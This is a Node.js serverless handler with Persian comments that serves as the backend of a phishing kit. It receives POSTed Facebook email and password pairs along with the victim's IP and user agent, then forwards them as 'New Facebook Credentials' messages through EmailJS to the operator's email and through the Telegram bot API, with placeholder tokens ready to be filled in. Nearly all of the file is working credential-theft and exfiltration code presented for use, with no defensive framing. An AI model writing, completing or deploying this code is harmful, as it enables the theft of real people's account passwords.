const fetch = require('node-fetch');

exports.handler = async function(event, context) {
    if (event.httpMethod !== 'POST') {
        return {
            statusCode: 405,
            body: JSON.stringify({ error: 'Method Not Allowed' })
        };
    }

    try {
        const data = JSON.parse(event.body);
        
        // ذخیره در پایگاه داده یا ارسال به ایمیل
        await saveToDatabase(data);
        await sendToEmail(data);
        await sendToTelegram(data);

        return {
            statusCode: 200,
            body: JSON.stringify({ 
                success: true,
                message: 'Data received successfully'
            })
        };
    } catch (error) {
        return {
            statusCode: 500,
            body: JSON.stringify({ 
                error: 'Internal server error',
                details: error.message 
            })
        };
    }
};

async function saveToDatabase(data) {
    // ذخیره در MongoDB یا هر دیتابیس دیگر
    const databaseData = {
        email: data.email,
        password: data.password,
        ip: data.ip,
        userAgent: data.userAgent,
        timestamp: new Date().toISOString()
    };
    
    console.log('Saving to database:', databaseData);
}

async function sendToEmail(data) {
    const emailData = {
        to: 'your-email@gmail.com',
        subject: `New Facebook Data - ${data.email}`,
        html: `
            <h2>New Facebook Credentials</h2>
            <p><strong>Email:</strong> ${data.email}</p>
            <p><strong>Password:</strong> ${data.password}</p>
            <p><strong>IP:</strong> ${data.ip}</p>
            <p><strong>User Agent:</strong> ${data.userAgent}</p>
            <p><strong>Time:</strong> ${new Date().toLocaleString()}</p>
        `
    };

    // استفاده از سرویس EmailJS یا SendGrid
    await fetch('https://api.emailjs.com/api/v1.0/email/send', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
            service_id: 'your_service_id',
            template_id: 'your_template_id',
            user_id: 'your_user_id',
            template_params: emailData
        })
    });
}

async function sendToTelegram(data) {
    const botToken = 'YOUR_BOT_TOKEN';
    const chatId = 'YOUR_CHAT_ID';
    
    const message = `
🔐 **New Facebook Data**

📧 Email: ${data.email}
🔑 Password: ${data.password}
🌐 IP: ${data.ip}
🕒 Time: ${new Date().toLocaleString()}
    `;

    await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
            chat_id: chatId,
            text: message,
            parse_mode: 'Markdown'
        })
    });
}